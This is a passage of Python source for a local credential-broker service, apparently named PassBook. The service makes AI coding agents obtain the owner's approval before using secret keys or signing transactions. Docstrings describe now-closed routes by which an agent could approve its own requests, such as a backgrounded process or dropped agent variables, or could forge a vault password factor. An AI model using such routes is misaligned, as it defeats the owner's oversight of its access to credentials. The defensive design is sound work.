    except Exception:  # noqa: BLE001 - not knowing who asked must never fail the asking
        return 0


def _recent_askers() -> list[int]:
    now = time.time()
    with _PENDING_LOCK:
        for party in [party for party, seen in _ASKERS.items() if now - seen > _ASKER_SECONDS]:
            _ASKERS.pop(party, None)
        return list(_ASKERS)


def _is_the_held_key(unwrapped: bytes, workspace: str) -> bool:
    """Is the key a factor just produced the one this service is holding for the workspace?

    A factor proves its owner by producing the vault's data key. "It opened something in vault.json" proves
    less: that file is the owner's to write, so a program running as them can append a password factor of its
    own, wrapping any 32 bytes, and its password then opens *that*. Until 2026-12-02 the three checks that
    stand for "the owner is here" (an answer's password, a change to the rules, pairing a machine) unwrapped
    a key, threw it away, and said yes.

    While the workspace is open, the key must be the held one. While it is shut there is nothing to compare
    with, and nothing sealed can be granted either, so the file's own answer stands as before.
    """
    held, _ = _held_dek(workspace)
    return held is None or secrets.compare_digest(bytes(unwrapped), held)


def _owner_password_ok(password: str, workspace: str, root: Path | None) -> bool:
    """Whether this is the password that opens the workspace's vault, to the key held here. Never raises."""
    now = time.time()
    with _PENDING_LOCK:
        _PASSWORD_FAILS[:] = [at for at in _PASSWORD_FAILS if now - at < _PASSWORD_WINDOW]
        if len(_PASSWORD_FAILS) >= _PASSWORD_TRIES:
            return False
    try:
        import passbook_vault
        vault_root = passbook_vault.workspace_root(workspace, _workspace_environ(workspace, root))
        profile = passbook_vault.active_profile_id(root=vault_root)
        if profile and _is_the_held_key(
                passbook_vault.unlock_with_password(profile, str(password), root=vault_root), workspace):
            return True
    except Exception:  # noqa: BLE001 - a wrong password and a missing vault are both "no"
        pass
    with _PENDING_LOCK:
        _PASSWORD_FAILS.append(now)
    return False


def _answered_through(answerer: Mapping[str, Any], parties: Iterable[int], said_agent: str) -> str | None:
    """How the system vouches for where an answer came from: "PassBook window", "HivemindOS", or "" for neither.
    None where signatures cannot be asked about (not macOS), and the older rule decides.

    * **PassBook window.** The answering process was started directly by the PassBook app, the signed native
      program a person clicks in. The app starts its own command line only when its window is pressed, and
      asks for Touch ID first where an answer is wide or stands for long (main.rs, `resolve`). Anything else
      that runs that command line, an agent among them, is not the app's child.
    * **HivemindOS.** The answering process runs under the owner's other signed app, which makes its own
      check of the owner before it answers (its window session; Touch ID past an hour). Not from inside the
      session that asked, and not an agent's: that app runs agents too, and they are not it.
    """
    try:
        import passbook_lineage
        import passbook_peer
    except ImportError:
        return None
    if passbook_peer.satisfies(os.getpid(), passbook_peer.PASSBOOK_APP) is None:
        return None
    pid = int(answerer.get("pid") or 0)
    if not pid:
        return ""
    parents = passbook_lineage.table()
    above = passbook_lineage.chain(pid, parents)[1:]
    if above and passbook_peer.satisfies(above[0], passbook_peer.PASSBOOK_APP):
        return "PassBook window"
    if said_agent or not any(passbook_peer.satisfies(ancestor, passbook_peer.HIVEMINDOS_APP) for ancestor in above):
        return ""
    if any(passbook_lineage.inside(pid, int(party), parents) for party in parties if party):
        return ""
    return "HivemindOS"


def _answer_paired_agents(root: Path | None) -> None:
    """Answer agents paired from Give an agent access (passbook_agents.serve). Never raises, and never stops for
    good: a service that stopped looking would leave every paired agent waiting until it was restarted."""
    while True:
        try:
            import passbook_agents
            passbook_agents.serve(threading.Event(), root=root)
        except ImportError:
            return  # this installation does not have the module
        except Exception:  # noqa: BLE001 - a crash here must not take the service down
            time.sleep(20)


def _agent_approve(payload: Mapping[str, Any], root: Path | None,
                   caller: Mapping[str, Any] | None) -> dict[str, Any]:
    """Accept an agent its owner paired: only from PassBook's own window (which asks Touch ID first) or with the
    vault's password. An agent cannot approve its own pairing from its shell."""
    import passbook_agents
    password = str(payload.get("password") or "")
    proof, why = _answer_proof([], dict(caller or {}), password=password, workspace=passbook.ROOT_WORKSPACE_ID,
                               root=root)
    if not proof:
        return {"ok": False, "code": OWNER_REQUIRED, "error": why}
    try:
        answer = passbook_agents.approve(str(payload.get("inviteId") or ""), int(payload.get("number") or 0),
                                         root=store_root(root))
    except passbook_agents.AgentError as error:
        return {"ok": False, "code": error.code, "error": str(error)}
    except (TypeError, ValueError):
        return {"ok": False, "code": "bad-number", "error": "Choose one of the numbers PassBook shows."}
    _record("approve", ["*"], app="give an agent access", granted=True,
            reason=f"paired {answer['agent']['name']} ({proof})"[:200], workspace="", root=root)
    return answer


def _agent_share(payload: Mapping[str, Any], root: Path | None,
                 caller: Mapping[str, Any] | None) -> dict[str, Any]:
    """Share one key with the next agent that uses the message this makes: the owner's yes, given before the request
    instead of on its card. So it takes the same proof as that card, and leaves the same yes behind."""
    import passbook_agents
    key, span = str(payload.get("key") or "").strip(), str(payload.get("for") or "").strip()
    once = span == "once"
    try:
        seconds = 0 if once else access.parse_grant_duration(span)
    except ValueError as error:
        return {"ok": False, "code": "bad-duration", "error": str(error)}
    workspace = _operation_workspace([key], str(payload.get("workspace") or ""), root) if key else ""
    if not workspace:
        return {"ok": False, "code": "missing-key", "error": f"No workspace on this computer holds {key or 'that key'}."}
    if _held_dek(workspace)[0] is None:
        return {"ok": False, "code": "locked", "error": "PassBook is locked. Sign in, then share the key."}
    verdict = access.decide_key("codex", key, read_policy(root), root=root, workspace=workspace, project="")
    if verdict["outcome"] == "refuse":  # said now, and not to the agent later
        return {"ok": False, "code": "refused", "error": f"{key} has a rule that would refuse every agent: "
                                                         f"{verdict['why']}. Change it on the key first."}
    proof, why = _answer_proof([], dict(caller or {}), password=str(payload.get("password") or ""),
                               workspace=workspace, root=root)
    if not proof:
        return {"ok": False, "code": OWNER_REQUIRED, "error": why}
    how_long = "for one request" if once else access.describe_grant(seconds)

    def grant(agent: Mapping[str, Any], share: Mapping[str, Any]) -> Callable[[], None]:
        name = passbook_agents.paired_name(agent)
        if once:
            held = {"app": name, "agent": name, "keys": [key], "workspace": workspace, "project": "",
                    "approved_by": SHARED, "command": "", "expires": float(share["until"])}
            with _PENDING_LOCK:
                _LATE_PASSES.append(held)

            def undo() -> None:
                with _PENDING_LOCK:
                    _LATE_PASSES[:] = [row for row in _LATE_PASSES if row is not held]
        else:
            unlock = access.open_session(duration=seconds, keys=[key], app=name, agent=name, workspace=workspace,
                                         reason="you shared it from PassBook", approved_by=proof, root=store_root(root))

            def undo() -> None:
                access.close_session(unlock["id"], root=store_root(root))
        _record("unlock", [key], app=name, granted=True, workspace=workspace, root=root,
                reason=f"{access.agent_label(name)} connected with the message you shared, and may use this {how_long}")
        return undo

    try:
        answer = passbook_agents.share(key, seconds=seconds, once=once, workspace=workspace, grant=grant,
                                       root=store_root(root))
    except passbook_agents.AgentError as error:
        return {"ok": False, "code": error.code, "error": str(error)}
    import passbook_grant
    _record("approve", [key], app="share a key", granted=True, workspace=workspace, root=root,
            reason=f"made a message that lets one agent use it {how_long} ({proof})")
    return {**answer, "sites": passbook_grant.destinations_for(key, read_policy(root))}


# Who allowed a use, when it was a share its owner made (`_agent_share`) and not an answer to a card.
SHARED = "a key you shared"


def _answer_proof(parties: Iterable[int], answerer: Mapping[str, Any] | None, *,
                  password: str = "", workspace: str = "", root: Path | None = None,
                  said_agent: str = "") -> tuple[str, str]:
    """(what proves this answer is the owner's, "") or ("", why it is not accepted).

    An allow is the owner's when it comes with something a program running as them cannot produce:

      * the PassBook app's own window, or the owner's HivemindOS app (`_answered_through`);
      * the vault's password, which opens to the key this service holds;
      * their phone's signature (`answerer` is None: verified before it reaches here).

    It used to be the owner's unless it was caught coming from the session that asked: by the caller saying
    it was an agent, or by its ancestry. Both are the caller's to arrange. A command started in the
    background and left to init has no ancestry, and one that drops its agent variables says nothing, so an
    agent's own `passbook approve` was accepted, for any span, and recorded as the owner's (review,
    2026-12-02). Where signatures cannot be asked about, that older rule is still the one applied.
    """
    if answerer is None:
        return "phone", ""
    if not _owner_check_on():
        return "unchecked", ""
    if password:
        if _owner_password_ok(password, workspace, root):
            return "password", ""
        return "", "That is not the password for this vault, so the answer was not accepted."
    through = _answered_through(answerer, list(parties), said_agent)
    if through:
        return through, ""
    if through == "":
        return "", ("This answer did not come from PassBook's window or your phone, so it was not accepted "
                    "without your vault password. Answer in PassBook, or type the password here.")
    # No signatures to ask about on this system: the session that asked may not answer itself.
    where = "inside the session that asked"
    same = bool(said_agent)
    if same:
        where = "a coding agent's own session"
    else:
        pid = int(answerer.get("pid") or 0)
        wanted = [int(party) for party in parties if party]
        if not pid or not wanted:
            return "unplaced", ""  # unknown is never treated as the asker
        try:
            import passbook_lineage
            parents = passbook_lineage.table()
            same = any(passbook_lineage.inside(pid, party, parents) for party in wanted)
        except Exception:  # noqa: BLE001
            return "unplaced", ""
    if not same:
        return "outside the asking session", ""
    return "", (f"This answer came from {where}, so it was not accepted. "
                "The owner answers in the PassBook window, on their phone, or from a terminal of their own.")


def _answer_refusal(parties: Iterable[int], answerer: Mapping[str, Any] | None, *,
                    password: str = "", workspace: str = "", root: Path | None = None,
                    said_agent: str = "") -> str:
    """Why this answer is not accepted, or "" when it is (`_answer_proof`)."""
    return _answer_proof(parties, answerer, password=password, workspace=workspace, root=root,
                         said_agent=said_agent)[1]


APP_BUNDLE_ID = "app.hivemindos.passbook"

def _window_is_running() -> bool:
    """Whether this person's PassBook app is already open here (its window may well be closed)."""
    try:
        return subprocess.run(["/usr/bin/pgrep", "-x", "-U", str(os.getuid()), "passbook-app"],
                              capture_output=True, timeout=3).returncode == 0
    except (OSError, subprocess.SubprocessError):
        return False


def _wake_the_window() -> bool:
    """Start PassBook without bringing it forward. True if it is now running.

    Nothing else can answer a held request. `passbook approve` exists, but the
    notification says "waiting for you", and the place that waiting ends is the
    window — so if it is not open, the useful thing to do about a request that
    needs a person is to open it, not to describe it into an empty room.

    `-g` leaves the focus where it is and `-j` starts it hidden, so a request
    that arrives mid-sentence does not take the keyboard away from whatever you
    were typing into. The notification is what brings it forward, when you ask.

    Only when it is not running. To an app that is, macOS delivers `open` as a click on its Dock icon, whatever
    the flags, and since the notch (2026-12-24) PassBook answers that click by showing and
    focusing its window: every request took the keyboard. Liam, 2026-12-25: "keeps focusing the damn passbook
    menu i cant work". A running PassBook watches the queue by itself and asks in its notch or a banner.
    """
    if os.environ.get("PASSBOOK_NO_LAUNCH"):
        return False
    if _window_is_running():
        return True
    try:
        # Without the agent markers this broker may have inherited (it is often
        # started from an agent's shell): the window `open` starts inherits this
        # environment, and its owner's every Allow was refused as the agent's own.
        done = subprocess.run(["open", "-g", "-j", "-b", APP_BUNDLE_ID],
                              capture_output=True, timeout=8, env=access.without_agent_markers())
        return done.returncode == 0
    except (OSError, subprocess.SubprocessError):
        return False


def notify(kind: str, app: str, keys: list[str], *, host: str = "") -> None:
    """Put the request in front of the person, outside the app window.

    The PassBook window is usually not the one you are looking at, and a
    request that waits three minutes in a window nobody has open is a request
    that times out. Never raises and never blocks for long: a machine with no
    notifier is a machine that still has to work.

    On macOS the window posts the banner and this only makes sure there is a
    window to post it. `osascript -e 'display notification'` used to do it from
    here, and it cannot be made to look right: `osascript` is a Script Editor
    helper, so the banner carried an AppleScript icon and clicking it opened
    Script Editor's open-a-file panel. A notification about credentials has to
    come from the app that holds them, and it has to open that app.

    Key NAMES only. A notification banner is drawn by the OS, may be logged by
    it, and is visible to anyone glancing at the screen.
    """
    if os.environ.get("PASSBOOK_NO_NOTIFY"):
        return
    named = ", ".join(keys[:3]) + (f" and {len(keys) - 3} more" if len(keys) > 3 else "")
    verb = {"add": "wants to add", "modify": "wants to change",
            "delete": "wants to remove", "send": "wants to send",
            TRANSACT: "wants to sign a transaction with"}.get(kind, "is asking to use")
    body = f"{app} {verb} {named or 'a credential'}" + (f" to {host}" if kind == "send" and host else "")
    try:
        if sys.platform == "darwin":
            if _wake_the_window():
                return
            # No PassBook on this machine — a CLI-only install, where the
            # answer comes from `passbook approve`. Say it however we can.
            script = ('display notification {} with title "PassBook" subtitle {}'
                      .format(json.dumps(body), json.dumps("Waiting for you")))
            subprocess.run(["osascript", "-e", script], capture_output=True, timeout=5)
        elif sys.platform.startswith("linux"):
            subprocess.run(["notify-send", "PassBook", body], capture_output=True, timeout=5)
        elif sys.platform.startswith("win"):
            subprocess.run(
                ["powershell", "-NoProfile", "-Command",
                 "[reflection.assembly]::LoadWithPartialName('System.Windows.Forms');"
                 f"[System.Windows.Forms.MessageBox]::Show({json.dumps(body)},'PassBook')"],
                capture_output=True, timeout=5)
    except (OSError, subprocess.SubprocessError):
        pass


def resolve(request_id: str, *, approve: bool, remember: str = "", approved_by: str = "owner",
            answerer: Mapping[str, Any] | None = None, password: str = "",
            said_agent: str = "") -> dict[str, Any]:
    """Answer one waiting request, optionally letting it stand afterwards.

    `remember` is how long the same agent may use the same keys without asking
    again: a duration, or `forever` for until its owner ends it. Checked before
    anything is decided, so a span that cannot be granted leaves the request
    waiting for a real answer instead of approved and unremembered.
    """
    with _PENDING_LOCK:
        item = _PENDING.get(str(request_id))
        if item is None:
            return {"ok": False, "detail": "No request is waiting under that id."}
        waiting = dict(item)
    remember = str(remember or "").strip() if approve else ""
    if remember and waiting["kind"] == TRANSACT:
        if remember not in {choice["for"] for choice in waiting.get("choices") or []}:
            return {"ok": False, "detail": "That is not something this transaction can be allowed for."}
    elif remember:
        if waiting["kind"] != "read":
            return {"ok": False, "detail": "Only a request to use a key can be remembered. "
                                           "A change is approved one at a time."}
        if waiting.get("_once"):
            return {"ok": False, "detail": "PassBook cannot tell which program asked, so this request can only "
                                           "be allowed once."}
        try:
            access.parse_grant_duration(remember)
        except ValueError as error:
            return {"ok": False, "detail": str(error)}
    if approve and waiting["kind"] == TRANSACT:
        # Neither shows what a transaction does, so neither may allow one, with a password or without. A phone's page
        # comes from the relay, as a paired agent's requests do: a relay that was taken over could propose and allow.
        if answerer is None or (_owner_check_on() and _answered_through(
                answerer, [waiting.get("_party") or 0], said_agent) == "HivemindOS"):
            return {"ok": False, "code": OWNER_REQUIRED,
                    "detail": "A transaction is allowed in PassBook on this computer, where it says what it does."}
    # A password that came with an answer is that answer's proof, wherever it came from: the
    # window sends one for a request for many keys on a device without Touch ID, and a wrong
    # one must not be passed over because nothing else about the answer looked wrong. A right
    # one is what `_answer_refusal` would accept from inside the asking session too.
    proved = bool(approve and password) and _owner_password_ok(password, waiting["workspace"],
                                                                Path(waiting["_root"]))
    if approve and password and not proved:
        _record("denied", waiting["keys"] or ["*"], app=waiting["app"], granted=False,
                reason="an approval came with the wrong vault password and was not accepted",
                workspace=waiting["workspace"], root=Path(waiting["_root"]))
        return {"ok": False, "code": OWNER_REQUIRED,
                "detail": "That is not the password for this vault, so the answer was not accepted."}
    if approve and proved:
        # The window sends the password too, for a wide request on a device with no Touch ID: say which it was.
        through = _answered_through(answerer, [waiting.get("_party") or 0], said_agent) if answerer else None
        if through:
            approved_by = f"{through}, with the vault password"
        elif through == "":
            approved_by = "owner, with the vault password"
        # Where there is no signature to ask about, the label stays what the caller gave it.
    elif approve:
        how, refusal = _answer_proof([waiting.get("_party") or 0], answerer,
                                     workspace=waiting["workspace"], root=Path(waiting["_root"]),
                                     said_agent=said_agent)
        if refusal:
            _record("denied", waiting["keys"] or ["*"], app=waiting["app"], granted=False,
                    reason=(f"an approval from {said_agent}'s own session was not accepted" if said_agent
                            else "an approval with no proof of the owner was not accepted")[:200],
                    workspace=waiting["workspace"], root=Path(waiting["_root"]))
            return {"ok": False, "code": OWNER_REQUIRED, "detail": refusal}
        if waiting["kind"] == TRANSACT and how not in ("PassBook window", "unchecked"):
            # Where no signature can say which program answered, being outside the asking session is not enough: a paired
            # agent has no session here to be outside of.
            return {"ok": False, "code": OWNER_REQUIRED,
                    "detail": "A transaction needs your vault password here. Allow it in PassBook's window."}
        if how in ("PassBook window", "HivemindOS"):
            # What the system vouched for, in place of what the caller called itself (`--by` is free text).
            approved_by = how
    with _PENDING_LOCK:
        item = _PENDING.get(str(request_id))
        if item is None or item["decision"]:
            return {"ok": False, "detail": "That request has already been answered."}
        item["decision"] = "approve" if approve else "deny"
        item["approved_by"] = approved_by
        if item["kind"] == TRANSACT:
            item["_picked"].update(span=remember, by=approved_by)
        event = item["event"]
        # Its agent stopped waiting: nothing will collect this answer but its next try.
        late = bool(item.get("_stopped_at")) and not item.get("_waiters")
        if late:
            _PENDING.pop(str(request_id), None)
            if approve and not remember and item["kind"] == "read":
                _LATE_PASSES.append({"app": item["app"], "agent": item.get("agent") or "",
                                     "keys": list(item["keys"]), "workspace": item["workspace"],
                                     "project": item.get("project") or "", "approved_by": approved_by,
                                     "command": item.get("command") or "",
                                     "expires": time.time() + LATE_SECONDS})
    if approve and item["kind"] == "send":
        # Saved before the waiting request is woken, so the proxy it is holding finds the host allowed.
        _send_allowed(item, approved_by)
    also = item.get("_also_send")
    if approve and isinstance(also, dict):
        # The one card for a `passbook use` request also asked whether its keys may go to this host.
        also["answered"] = _send_allowed({**item, **also, "kind": "send"}, approved_by)
    if late and approve and not remember and item["kind"] == "read":
        _record("approve", item["keys"], app=item["app"], granted=True,
                reason=f"allowed after {item.get('asker') or item['app']} stopped waiting: its next try, once, "
                       f"within {LATE_SECONDS // 60} minutes (answered by {approved_by})"[:200],
                workspace=item["workspace"], root=Path(item["_root"]))

    unlock, settled = None, {}
    if approve and remember and item["kind"] != TRANSACT:  # an allowance is written by passbook_tx, as it signs
        unlock = access.open_session(
            duration=remember, keys=item["keys"], app=item["app"], agent=item.get("agent") or "",
            reason=f"approved: {item['reason']}"[:200], approved_by=approved_by,
            workspace=item["workspace"], root=Path(item["_root"]),
            # An agent's span is for the agent and these keys, whatever command it runs next (`_guard_commands`).
            # A program that only names itself is held to the command it was allowed.
            commands=[item["command"]] if item.get("command") and not item.get("agent") else ())
        _record("unlock", item["keys"], app=item["app"], granted=True,
                reason=f"{item.get('asker') or item['app']} may use these "
                       + (f"in `{str(item['command'])[:80]}` " if item.get("command") and not item.get("agent") else "")
                       + f"{access.describe_grant(unlock['duration_seconds'])} (answered by {approved_by})"[:200],
                workspace=item["workspace"], root=Path(item["_root"]))
        settled = _settle_covered(unlock, root=Path(item["_root"]))
    event.set()
    return {"ok": True, "decision": item["decision"], "session": (unlock or {}).get("id", ""),
            "settled": settled,
            "remembered": access.describe_grant(unlock["duration_seconds"]) if unlock else "",
            "late": late}


def _send_allowed(item: Mapping[str, Any], approved_by: str) -> bool:
    """The owner said yes to sending these keys to this host: save it, in force, for each key.

    A yes is saved rather than spent once. The question is "may KEY go to HOST", and the honest answer to it
    does not change between one request and the next: a one-time pass would put the same card in front of
    the owner on every call an agent makes to the same API, which is the friction this exists to remove.
    The host is added to the key's guard exactly as `passbook guard KEY --to HOST` would add it, so it
    shows on the key's page and comes off the same way. A key its owner has been allowing one endpoint at a
    time on this host is given this endpoint instead (`_kept_entry`), not the whole host.

    A risky request (`risky` on the card) is the exception: the yes lets that one request through
    (`_decide_hosts`) and nothing is saved, so the next one is asked about again.
    """
    host = str(item.get("host") or "")
    root = Path(item["_root"])
    keys = list(item.get("keys") or [])
    if not host or not keys:
        return False
    if item.get("risky"):
        gone = bool(item.get("_stopped_at")) and not item.get("_waiters")
        _record("approve", keys, app=item["app"], granted=True,
                reason=(f"may be sent to {host} for one request, which {item['risky']}; not kept"
                        + ("; it had stopped waiting, so nothing was sent" if gone else "")
                        + f" (answered by {approved_by})")[:200],
                workspace=item["workspace"], root=root)
        return True
    kept: list[str] = []
    try:
        policy = read_policy(root)
        for key in keys:
            kept.append(_kept_entry(key, item, policy))
            access.set_guard(key, policy, destinations=[kept[-1]])
        _write_rules(policy, root)
    except Exception as error:  # noqa: BLE001 - an answer must still be recorded, and say what went wrong
        _record("denied", keys, app=item["app"], granted=False,
                reason=f"allowed to go to {host}, but that could not be saved: {error}"[:200],
                workspace=item["workspace"], root=root)
        return False
    _record("approve", keys, app=item["app"], granted=True,
            reason=f"may be sent to {', '.join(sorted(set(kept)))} from now on (answered by {approved_by})"[:200],
            workspace=item["workspace"], root=root)
    return True


def _kept_entry(key: str, item: Mapping[str, Any], policy: Mapping[str, Any]) -> str:
    """What a yes to a `send` adds to this key's guard: the host; or, when the key's guard already names
    paths or methods on this host, this endpoint as `METHOD host/path`, with the path's IDs as `*`
    (`passbook_grant.path_template`), so a key allowed one endpoint at a time stays that way."""
    import passbook_grant

    host = str(item.get("host") or "")
    method = str(item.get("method") or "")
    if method and passbook_grant.path_limited(key, host, policy):
        return f"{method} {host}{passbook_grant.path_template(str(item.get('path') or ''))}"
    return host


def _guard_commands(allowed: list[str], refused: list, command: Sequence[str], policy: Mapping[str, Any], *,
                    app: str, reason: str, workspace: str, project: str, root: Path | None,
                    payload: Mapping[str, Any], caller: Mapping[str, Any] | None,
                    waiting: Callable[[list[str]], Any] | None = None, own_work: bool = False) -> list[str]:
    """The second bound on a run: a guarded key goes only into a command its owner has allowed.

    Allowed means its guard names the command, or the owner gave this agent a span for the key that is still
    open, or (for a program that only names itself) said yes to the key in this exact command for a span that is
    still open. Liam, 2026-12-18, after a "1 week" for the Cloudflare keys asked again at the next command:
    "It's about the key ... Claude Code now has 1 week where it doesn't have to bother me about my Cloudflare
    tokens." The key still never comes back as a value, and its output is still scrubbed. Otherwise the owner
    is asked, on PassBook's own key card: the same
    card as any key, with Allow once, an hour, a day, and the longer spans behind Touch ID or a passkey,
    and the command written on it. Liam, 2026-12-11, after a guarded Cloudflare key was withheld from a
    script with nobody asked: "u cant just prompt my passbook asking me to approve like all the other
    keys", then "make it use the exact same passbook prompt UI that lets me select the amount of time".
    The span answers this key in this command: `access.open_session(commands=...)`. Asked only when
    nothing else was refused, so a yes is never spent on a run that goes ahead without the rest of what
    it asked for. Never asked in a chat, as no guarded key is. Returns the keys that may go in; the rest
    are added to `refused` with the reason.
    """
    import passbook_grant
    if own_work:  # PassBook's own sealed command, not one somebody wrote: there is no command to ask about
        return list(allowed)
    agent = _agent_of(payload)
    keeping, unbound, line, said = [], [], "", {}
    for key in allowed:
        verdict = passbook_grant.command_allowed(key, command, policy)
        if verdict["allowed"]:
            keeping.append(key)
        elif verdict.get("askable"):
            line = str(verdict.get("line") or "")
            if (access.command_session_covers(app, key, line, root=root, workspace=workspace, agent=agent)
                    or (agent and access.session_covers(app, key, root=root, workspace=workspace, agent=agent))):
                keeping.append(key)
            else:
                unbound.append(key)
                said[key] = verdict["why"]
        else:
            refused.append((key, verdict["why"]))
    if not unbound:
        return keeping
    if refused:
        refused.extend((key, said[key]) for key in unbound)
        return keeping
    passed = _spend_late_pass(app, agent, unbound, workspace, project, command=line)
    if passed:
        _record("use", unbound, app=app, granted=True,
                reason=f"into `{line[:100]}`, allowed after it stopped waiting (answered by {passed})"[:200],
                workspace=workspace, root=root)
        return keeping + unbound
    request_id, event = _queue(app, unbound, reason, kind="read", workspace=workspace, project=project,
                               root=root, caller=caller, agent=agent,
                               account=_account_of(payload), face=_face_of(payload), command=line)
    _record("ask", unbound, app=app, granted=False, reason=f"to run `{line[:100]}`: {reason}"[:200],
            workspace=workspace, root=root)
    if waiting is not None:
        try:
            waiting(unbound)
        except Exception:  # noqa: BLE001 - saying so is a courtesy; the question is still open
            pass
    decision = _await_decision(request_id, event)
    if decision == "approve":
        keeping.extend(unbound)
    else:
        waited = ("no answer in time; its card leaves PassBook when the wait ends,"
                  " so tell its owner and try again once they are at PassBook")
        refused.extend((key, "declined" if decision == "deny" else waited) for key in unbound)
    return keeping


def _allowances(root: Path | None) -> list[dict[str, Any]]:
    try:
        import passbook_tx
        return passbook_tx.allowances(store_root(root), lambda workspace: _held_dek(workspace)[0])
    except Exception:  # noqa: BLE001 - a list that cannot be read must not take the whole status with it
        return []


def ask_transaction(*, agent: str, key: str, workspace: str, root: Path | None, reason: str, shown: Mapping[str, Any],
                    choices: Sequence[Mapping[str, str]]) -> tuple[str, str, Any]:
    """Put one transaction to its owner and wait: ("approve" | "deny" | "timeout", the daily limit picked or "", a
    function that says how far it has come, for the page they allowed it on).

    `shown` is what the network says it does (passbook_tx.card). No standing yes, late pass or span for the key covers
    a transaction, and no other request ever joins its card: one yes, for exactly this one."""
    with _PENDING_LOCK:
        if any(item["kind"] == TRANSACT and item.get("agent") == agent and not item["decision"] for item in _PENDING.values()):
            busy = True
        else:
            busy = False
    if busy:
        import passbook_tx
        raise passbook_tx.Stop("one-at-a-time", "Another transaction from this agent is waiting for its owner. Send this one "
                                                "once that is answered.")
    _ASKING.paired = agent.startswith(access.PAIRED) and not agent.endswith(access.UNVOUCHED)
    picked: dict[str, str] = {}
    try:
        request_id, event = _queue(agent, [key], reason, TRANSACT, workspace=workspace, root=root, agent=agent,
                                   transaction={"shown": shown, "choices": choices, "picked": picked})
        _record("ask", [key], app=agent, granted=False, reason=f"to sign: {shown.get('headline')}"[:200], workspace=workspace,
                root=root)
        decision = _await_decision(request_id, event)
    finally:
        _ASKING.paired = False
    if decision != "approve":
        _record("denied", [key], app=agent, granted=False, workspace=workspace, root=root,
                reason=f"{'no answer in time' if decision == 'timeout' else 'declined'}: {shown.get('headline')}"[:200])
        return decision, "", lambda **_said: None
    _record("approve", [key], app=agent, granted=True, workspace=workspace, root=root,
            reason=f"{shown.get('headline')} (answered by {picked.get('by') or 'owner'})"[:200])

    def tell(**said: Any) -> None:
        with _PENDING_LOCK:
            _SENDING[request_id] = {"id": request_id, "asker": access.agent_label(agent), "keys": [key],
                                    "headline": shown.get("headline"), **said, "_at": time.time()}
    tell(state="checking", title="Checking it once more", line="Then PassBook signs it and sends it.")
    return decision, picked.get("span", ""), tell


def _sending() -> list[dict[str, Any]]:
    """Transactions their owner allowed, from the yes until a little after the network's answer."""
    with _PENDING_LOCK:
        for done in [ident for ident, item in _SENDING.items()
                     if item.get("over") and time.time() - item["_at"] > SENDING_SHOWN_SECONDS]:
            _SENDING.pop(done)
        return [{name: value for name, value in item.items() if not name.startswith("_")} for item in _SENDING.values()]


def _await_decision(request_id: str, event: threading.Event) -> str:
    event.wait(_approval_timeout())
    with _PENDING_LOCK:
        item = _PENDING.get(request_id)
        if item is None:
            return "deny"
        item["_waiters"] = max(0, int(item.get("_waiters") or 1) - 1)
        decision = item["decision"]
        if decision:
            if not item["_waiters"]:
                _PENDING.pop(request_id, None)
            return decision
        if not item["_waiters"]:
            if item["kind"] in ("read", "send"):
                # Kept, and still answerable, for LATE_SECONDS: see "an answer that comes after". A late Allow
                # on a `send` saves the host for the key, so the agent's next try goes through.
                item["_stopped_at"] = time.time()
                item["stopped"] = access._stamp(access._now())
            else:
                _PENDING.pop(request_id, None)
    return "timeout"


# ── serving ────────────────────────────────────────────────────────────────


def _record(op: str, keys: Iterable[str], *, app: str, granted: bool, reason: str,
            workspace: str = "", root: Path | None = None) -> None:
    """Stamp a decision. The reason this whole thing exists, so it is not optional
    in the sense of being skipped — only in the sense of being absent entirely."""
    try:
        import passbook_stamp

        passbook_stamp.stamp(op=op, keys=keys, app=app, granted=granted, reason=reason,
                             workspace=workspace or _here(root), root=root)
    except ValueError:
        # An op the ledger does not know is a bug here, not a runtime condition,
        # and swallowing it silently drops the row a later audit would look for.
        # It cost one already: `signin` went unrecorded until a test caught it.
        raise
    except Exception:  # noqa: BLE001 — a failed receipt must not fail a read
        pass


def _caller(connection: "socket.socket") -> dict[str, Any]:
    """Who is on the other end, as far as the system will say.

    Best effort by design: most honest software on a machine is unsigned, so an
    unverifiable caller is ordinary rather than suspicious. What matters is that
    the record says which it was, instead of implying a check that never ran.
    """
    try:
        import passbook_peer
    except ImportError:
        return _with_pid({"status": "unknown", "reason": "caller identification is not installed"}, connection)
    try:
        return _with_pid(passbook_peer.peer_identity(connection, team=passbook_peer.PASSBOOK_TEAM), connection)
    except Exception as error:  # noqa: BLE001 — identification must never fail a read
        return _with_pid({"status": "unknown", "reason": f"could not identify the caller: {error}"}, connection)


def _with_pid(identity: dict[str, Any], connection: Any) -> dict[str, Any]:
    """Add the caller's pid where the kernel will say it. It names a process, not an identity:
    it is what `_answer_refusal` uses to tell an answer from the session that asked."""
    if identity.get("pid"):
        return identity
    try:
        import passbook_lineage
        pid = passbook_lineage.peer_pid(connection)
    except Exception:  # noqa: BLE001
        pid = None
    return {**identity, "pid": pid} if pid else identity


# ── the signed-in vault ────────────────────────────────────────────────────
#
# A v2 store is opened by a data key derived from a password or a passkey. That
# key lives here, in this process's memory, and is never written down and never
# sent back over the socket. Callers ask for VALUES; they never receive the key
# that opens them, so a client that is later compromised cannot decrypt the
# store on its own or hand the key to anything else.
#
# Deriving inside the broker also keeps the password itself from ever reaching
# disk: it crosses one 0600 socket, becomes a key, and is dropped.

_VAULT_LOCK = threading.Lock()
# One open session per WORKSPACE, keyed by its id.
#
# There used to be exactly one, because there used to be one vault for the
# machine — so "which workspace am I in" and "whose key opens it" were
# unrelated questions and only the second could be asked. A workspace is
# already a separate store; giving it its own vault makes them one question,
# and this is the half that has to hold more than one answer at a time. Agents
# pinned to different workspaces run at the same time, and signing in to one
# must not close another.
_VAULT_STATE: dict[str, dict[str, Any]] = {}


def _here(root: Path | None = None) -> str:
    """The workspace this call is about. Never blank: `main` is the default."""
    import passbook

    try:
        source = {**os.environ, "HIVE_HOME": str(root)} if root is not None else os.environ
        return passbook.workspace(source) or passbook.ROOT_WORKSPACE_ID
    except Exception:  # noqa: BLE001 — an unreadable manifest is not locked
        return passbook.ROOT_WORKSPACE_ID


def _workspace_environ(workspace: str = "", root: Path | None = None) -> dict[str, str]:
    """A per-request binding. Never change the threaded daemon's environment."""
    source = dict(os.environ)
    if root is not None:
        source["HIVE_HOME"] = str(root)
    name = str(workspace or "").strip() or passbook.workspace(source) or passbook.ROOT_WORKSPACE_ID
    passbook.workspace_env_path(name, source)  # validate before any lookup
    source["HIVE_WORKSPACE"] = name
    source["HIVE_WORKSPACE_ID"] = name
    return source


def _child_context(payload: Mapping[str, Any], workspace: str, root: Path | None) -> dict[str, str]:
